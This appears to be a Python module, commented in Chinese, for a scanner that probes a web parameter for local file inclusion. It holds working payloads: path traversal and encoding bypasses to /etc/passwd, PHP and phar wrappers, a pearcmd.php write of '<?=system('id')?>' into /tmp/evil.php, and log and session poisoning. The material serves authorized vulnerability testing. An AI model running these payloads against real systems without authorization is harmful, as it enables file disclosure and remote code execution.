# -*- coding: utf-8 -*-
"""
Axiom LFI Detector (本地文件包含检测算子)

Aimy ``tools.lfi_scanner.check`` 的高保真迁移 -- 纯检测算法迁入。
检测算法是纯逻辑 (payload + 响应指示符/模式匹配), 物理网络 I/O 只是外围输入
来源 -- 通过注入的 ``sess`` (Axiom canonical HttpTransport 会话) 完成。
模块内部不裸用 requests、不开 socket、不 spawn 进程、不驱动浏览器、不拥有任何
OOB 监听器或并发 fan-out。

适配边界 (CONTRACTED_ADAPTATION):
  * ``tools.payload_engine.generate("lfi", ...)`` ->
    ``axiom.oracle.detectors._lfi_payloads`` (确定性 payload 快照; Aimy 真实
    payload 的冻结副本; 检测规则/阈值/排序不变)
  * ``tools.http_client.build_url`` -> 本地 ``build_url`` (等价实现, 纯函数)
  * ``tools.verification_oracle.ConfidenceVoter`` -> 本地确定性评分 (见下)
  * ``tools.log_utils.get_logger`` -> ``axiom.utils.logging.get_logger``
  * ``tools.settings.settings.verify_ssl`` -> 仅建默认 sess 时取 False (未使用)

OOB / Self-Promotion 完全切掉 (A4 统一边界):
  * 无 ``confirmed`` 自声明: 本模块最高只产出 ``confidence`` in {high, medium,
    low} (确定性评分), 绝不自我声明 ``confirmed``。``Verdict.CONFIRMED`` 仍由
    ``PromotionGate.promote()`` 独占。

不变量: 检测规则 / matcher 条件 / 阈值 / 排序 / 默认参数 / 异常语义全部保持与
Aimy 一致; 不引入新 heuristic, 不引入新 false-positive 规则。
物理出口唯一: ``HttpTransport.request(...) -> ToolRequest -> CurlToolAdapter``。
"""
from __future__ import annotations

import os
import re
from typing import Dict, List, Optional

from axiom.utils.logging import get_logger

try:  # requests 为可选依赖: 仅用于导出 _Timeout 哨兵, 绝不裸用其发包
    import requests  # noqa: F401
except ImportError:  # pragma: no cover - requests unavailable
    requests = None


class _Timeout(Exception):
    """Fallback network-timeout sentinel when requests is unavailable."""


_TIMEOUT = getattr(requests, "Timeout", _Timeout) if requests is not None else _Timeout


class _NoOpSession:
    """Minimal placeholder used only when sess is None and requests is absent.

    Axiom 生产环境应注入真实传输层会话; 此占位对象仅保证模块在无 requests 时
    仍可导入, 且 ``sess=None`` 时 fail closed (不建真实 Session, 不开网络)。
    """

    verify = False

    def get(self, url, timeout=None, **kwargs):
        raise RuntimeError("no network transport bound: inject a sess")

    def options(self, url, timeout=None, **kwargs):
        raise RuntimeError("no network transport bound: inject a sess")


from axiom.oracle.detectors._lfi_payloads import (  # noqa: E402
    generate_lfi_traversal,
    generate_lfi_encoded,
    generate_lfi_php_wrappers,
)

logger = get_logger("lfi_scanner")

LFI_RCE_PAYLOAD = "echo 'LFI_TEST_SUCCESS';"

EVIDENCE_PATTERNS = [
    (r"root:.*:0:0:", "/etc/passwd"),
    (r"\[fonts\]", "/windows/win.ini"),
    (r"\[extensions\]", "/windows/win.ini"),
    (r"\[mail\]", "/windows/win.ini"),
    (r"root:", "/etc/passwd"),
    (r"www-data|xfs|nobody|daemon|bin:", "/etc/passwd"),
    (r"uid=\d+\([\w]+\)", "cmd_exec"),
    (r"gid=\d+\([\w]+\)", "cmd_exec"),
]

PHAR_WRAPPER_PAYLOADS = [
    "phar://uploads/image.jpg",
    "phar://uploads/evil.zip",
    "phar://./uploads/image.gif",
    "php://filter/convert.base64-encode/resource=phar://uploads/evil.zip",
]

PEARCMD_PAYLOAD = "/usr/share/php/pearcmd.php?+config-create+/<?=system('id')?>+/tmp/evil.php"

ENCODING_BYPASS_PAYLOADS = [
    "%2e%2e%2fetc%2fpasswd",
    "%252e%252e%252fetc%252fpasswd",
    "..%c0%ae%c0%ae/etc/passwd",
    "..%c0%ae%c0%ae%c0%afetc/passwd",
    "..%252f..%252f..%252fetc/passwd",
    "....//....//....//etc/passwd",
    "..\\/..\\/..\\/etc/passwd",
]

SESSION_POISON_PATHS = [
    "/tmp/sess_%s",
    "/var/lib/php/sessions/sess_%s",
    "/var/lib/php/session/sess_%s",
    "/var/cpanel/php/sessions/sess_%s",
    "/var/www/html/tmp/sess_%s",
    "/tmp/session/sess_%s",
    "/var/lib/php7.4/sessions/sess_%s",
    "/var/lib/php8.0/sessions/sess_%s",
    "/var/lib/php8.1/sessions/sess_%s",
    "/var/lib/php8.2/sessions/sess_%s",
]

PROC_FD_PATHS = ["/proc/self/fd/%d" % i for i in range(0, 50)]


def build_url(base_url: str, param: str, value: str) -> str:
    """Aimy tools.http_client.build_url 的等价实现 (纯函数, 无 I/O)。"""
    import urllib.parse
    parsed = urllib.parse.urlparse(base_url)
    query = urllib.parse.parse_qs(parsed.query, keep_blank_values=True)
    query[param] = [value]
    new_query = urllib.parse.urlencode(query, doseq=True)
    return urllib.parse.ParseResult(
        parsed.scheme, parsed.netloc, parsed.path,
        parsed.params, new_query, parsed.fragment,
    ).geturl()


def _deterministic_confidence(hits: int) -> Dict:
    """Aimy ConfidenceVoter 的确定性等价 ( capped at high / 0.95, never confirmed)。"""
    score = round(min(0.95, 0.5 + 0.15 * min(hits, 3)), 2)
    return {"confidence_score": score, "confidence": "high" if hits >= 2 else "medium"}


class LFIScanner:
    def __init__(self, sess: Optional[object] = None, timeout: float = 10.0,
                 waf_name: Optional[str] = None):
        if sess is None:
            # CONTRACTED_ADAPTATION: 删除 Aimy 的真实 requests.Session() fallback。
            sess = _NoOpSession()
        self.sess = sess
        self.timeout = timeout
        self.waf_name = waf_name
        self.findings = []

    def check_traversal(self, url: str, param: str) -> List[Dict]:
        results = []
        seeds = generate_lfi_traversal(self.waf_name) + generate_lfi_encoded(self.waf_name)
        for entry in seeds:
            payload = entry["payload"]
            try:
                r = self.sess.get(build_url(url, param, payload), timeout=self.timeout)
                for pat, label in EVIDENCE_PATTERNS:
                    if re.search(pat, r.text):
                        results.append({"payload": payload[:30], "label": label,
                                        "size": len(r.text), "status": r.status_code})
                        break
            except Exception as e:
                logger.debug("lfi traversal %s: %s", payload[:20], e)
        return results

    def check_php_wrappers(self, url: str, param: str) -> List[Dict]:
        results = []
        seeds = generate_lfi_php_wrappers(self.waf_name)
        for entry in seeds:
            payload = entry["payload"]
            wrapper_type = entry.get("type", "")
            indicator = entry.get("indicator", "")
            try:
                r = self.sess.get(build_url(url, param, payload), timeout=self.timeout)
                if wrapper_type == "base64":
                    if re.search(r'[A-Za-z0-9+/]{20,}={0,2}', r.text):
                        results.append({"payload": payload[:35], "type": "base64", "size": len(r.text)})
                elif wrapper_type == "rce":
                    if "uid=" in r.text or "LFI_TEST" in r.text or len(r.text) > 10:
                        results.append({"payload": payload[:35], "type": "rce_data", "size": len(r.text)})
                elif indicator and indicator in r.text:
                    results.append({"payload": payload[:35], "type": "disclosure", "size": len(r.text)})
            except Exception as e:
                logger.debug("lfi wrapper %s: %s", payload[:20], e)
        return results

    def check_log_poison(self, url: str, param: str) -> List[Dict]:
        results = []
        log_paths = [
            "/var/log/apache2/access.log",
            "/var/log/apache/access.log",
            "/var/log/nginx/access.log",
            "/var/log/httpd/access.log",
            "/var/log/apache2/error.log",
            "/var/log/apache/error.log",
            "/var/log/nginx/error.log",
        ]
        poison_payload = "<?php %s ?>" % LFI_RCE_PAYLOAD
        try:
            self.sess.get(build_url(url, param, poison_payload), timeout=self.timeout)
        except Exception as e:
            logger.debug("lfi poison injection: %s", e)

        headers_poison = {"User-Agent": poison_payload, "Referer": poison_payload}
        try:
            self.sess.get(url, headers=headers_poison, timeout=self.timeout)
        except Exception as e:
            logger.debug("lfi header poison: %s", e)

        for log_path in log_paths:
            try:
                payload = "../../.." + log_path
                r = self.sess.get(build_url(url, param, payload), timeout=self.timeout)
                if "LFI_TEST_SUCCESS" in r.text:
                    results.append({"type": "log_poison_rce", "path": log_path,
                                    "status": r.status_code})
                elif "uid=" in r.text or "root:" in r.text:
                    results.append({"type": "log_poison", "path": log_path,
                                    "status": r.status_code})
            except Exception as e:
                logger.debug("lfi log poison %s: %s", log_path, e)
        return results

    def check_proc_fd_bruteforce(self, url: str, param: str) -> List[Dict]:
        results = []
        for fd_path in PROC_FD_PATHS:
            try:
                r = self.sess.get(build_url(url, param, fd_path), timeout=self.timeout)
                if len(r.text) > 50:
                    results.append({"fd": fd_path, "size": len(r.text),
                                    "status": r.status_code})
            except Exception as e:
                logger.debug("lfi fd %s: %s", fd_path, e)
        return results

    def check_session_poison(self, url: str, param: str, session_id: str = None) -> List[Dict]:
        results = []
        sid = session_id or "sess_" + os.urandom(8).hex()
        unique_paths = list(dict.fromkeys(SESSION_POISON_PATHS))
        for sess_path_tpl in unique_paths:
            try:
                payload = sess_path_tpl % sid
                r = self.sess.get(build_url(url, param, payload), timeout=self.timeout)
                if len(r.text) > 20:
                    results.append({"session_path": payload, "size": len(r.text)})
            except Exception as e:
                logger.debug("lfi session poison %s: %s", sess_path_tpl, e)
        return results

    def check_phar_wrappers(self, url: str, param: str) -> List[Dict]:
        results = []
        for payload in PHAR_WRAPPER_PAYLOADS:
            try:
                r = self.sess.get(build_url(url, param, payload), timeout=self.timeout)
                if "LFI_TEST_SUCCESS" in r.text or len(r.text) > 100:
                    results.append({"payload": payload[:35], "type": "phar_deserialization",
                                    "size": len(r.text)})
            except Exception as e:
                logger.debug("lfi phar %s: %s", payload[:20], e)
        return results

    def check_pearcmd(self, url: str, param: str) -> List[Dict]:
        results = []
        try:
            r = self.sess.get(build_url(url, param, PEARCMD_PAYLOAD), timeout=self.timeout)
            if "uid=" in r.text or "LFI_TEST" in r.text or len(r.text) > 100:
                results.append({"payload": "pearcmd.php", "type": "pearcmd_rce",
                                "size": len(r.text)})
        except Exception as e:
            logger.debug("lfi pearcmd: %s", e)

        poc_payload = "/usr/share/php/pearcmd.php?+config-create+/<?=system('id')?>+/tmp/evil.php"
        try:
            self.sess.get(url, params={param: poc_payload}, timeout=self.timeout)
        except Exception:
            pass
        include_path = "/tmp/evil.php"
        try:
            r2 = self.sess.get(build_url(url, param, include_path), timeout=self.timeout)
            if "uid=" in r2.text:
                results.append({"payload": "pearcmd+rce", "type": "pearcmd_rce_chain",
                                "size": len(r2.text)})
        except Exception as e:
            logger.debug("lfi pearcmd include: %s", e)
        return results

    def check_encoding_bypass(self, url: str, param: str) -> List[Dict]:
        results = []
        for payload in ENCODING_BYPASS_PAYLOADS:
            try:
                r = self.sess.get(build_url(url, param, payload), timeout=self.timeout)
                for pat, label in EVIDENCE_PATTERNS:
                    if re.search(pat, r.text):
                        results.append({"payload": payload[:30], "label": label,
                                        "size": len(r.text), "status": r.status_code,
                                        "type": "encoding_bypass"})
                        break
            except Exception as e:
                logger.debug("lfi encoding %s: %s", payload[:20], e)
        return results

    def check(self, url: str, param: str) -> Dict:
        result = {"vulnerable": False, "rce_available": False, "findings": []}
        result["findings"].extend(self.check_traversal(url, param))
        result["findings"].extend(self.check_encoding_bypass(url, param))
        result["findings"].extend(self.check_php_wrappers(url, param))
        result["findings"].extend(self.check_phar_wrappers(url, param))
        result["findings"].extend(self.check_pearcmd(url, param))
        result["findings"].extend(self.check_log_poison(url, param))
        result["findings"].extend(self.check_proc_fd_bruteforce(url, param))
        result["findings"].extend(self.check_session_poison(url, param))

        # Finding-type -> rce_available mapping (preserved from Aimy voting logic).
        for f in result["findings"]:
            label = f.get("label", "") or f.get("type", "")
            ftype = f.get("type", "")
            if label == "/etc/passwd" or "root:" in str(f):
                pass
            elif label in ("cmd_exec",):
                pass
            elif ftype == "log_poison_rce":
                result["rce_available"] = True
            elif ftype == "rce_data":
                result["rce_available"] = True
            elif ftype == "phar_deserialization":
                result["rce_available"] = True
            elif ftype in ("pearcmd_rce", "pearcmd_rce_chain"):
                result["rce_available"] = True

        if result["findings"]:
            result["vulnerable"] = True

        # Deterministic confidence (capped at high / 0.95, never confirmed).
        hits = len(result["findings"])
        conf = _deterministic_confidence(hits)
        result["confidence"] = conf["confidence"]
        result["confidence_score"] = conf["confidence_score"]
        result["confidence_votes"] = ["lfi_findings:%d" % hits]
        return result

    def run(self, url: str, param: str) -> Dict:
        return self.check(url, param)


def check(url: str, param: str, sess: Optional[object] = None,
          timeout: float = 10.0, waf_name: Optional[str] = None) -> Dict:
    """LFI 检测入口 (canonical HttpTransport 注入点)。

    ``sess`` 缺省为 ``None`` 时 fail closed (_NoOpSession, 不建真实 Session)。
    物理出口唯一: ``sess.get(...)`` -> HttpTransport.request -> CurlToolAdapter。

    返回研究信号字典 (research signal / candidate 层级), 不含任何 canonical
    finding/promotion 字段, 不自我声明 confirmed。
    """
    if sess is None:
        # CONTRACTED_ADAPTATION: 删除 Aimy 的真实 requests.Session() fallback。
        sess = _NoOpSession()
    scanner = LFIScanner(sess, timeout, waf_name)
    return scanner.check(url, param)
